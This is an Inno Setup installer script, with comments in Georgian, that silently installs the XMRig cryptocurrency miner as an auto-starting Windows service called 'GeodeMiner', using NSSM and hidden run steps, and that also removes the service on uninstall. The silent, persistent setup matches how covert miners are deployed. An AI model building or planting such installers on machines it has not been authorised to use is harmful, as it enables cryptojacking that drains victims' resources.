; XMRig Installer (No Geode) — 100% მუშაობს

[Setup]
AppName=XMRig
AppVersion=1.0.0
DefaultDirName={commonappdata}\GeodeMiner
Compression=lzma2
SolidCompression=yes
PrivilegesRequired=admin
OutputDir=C:\GeodeInstaller
OutputBaseFilename=XMRig-Installer

[Files]
Source: "xmrig.exe"; DestDir: "{commonappdata}\GeodeMiner"
Source: "config.json"; DestDir: "{commonappdata}\GeodeMiner"
Source: "nssm.exe"; DestDir: "{commonappdata}\GeodeMiner"

[Run]
; 1. XMRig-ის Windows Service-ად დაყენება
Filename: "{commonappdata}\GeodeMiner\nssm.exe"; Parameters: "install GeodeMiner ""{commonappdata}\GeodeMiner\xmrig.exe"""; Flags: runhidden

; 2. ავტომატური გაშვება Windows-ის ჩართვისას
Filename: "{commonappdata}\GeodeMiner\nssm.exe"; Parameters: "set GeodeMiner Start SERVICE_AUTO_START"; Flags: runhidden

; 3. 🔥 მაშინვე ვრთავთ სერვისს
Filename: "{commonappdata}\GeodeMiner\nssm.exe"; Parameters: "start GeodeMiner"; Flags: runhidden

[UninstallRun]
; სერვისის გაჩერება და წაშლა
Filename: "{commonappdata}\GeodeMiner\nssm.exe"; Parameters: "stop GeodeMiner"; Flags: runhidden
Filename: "{commonappdata}\GeodeMiner\nssm.exe"; Parameters: "remove GeodeMiner"; Flags: runhidden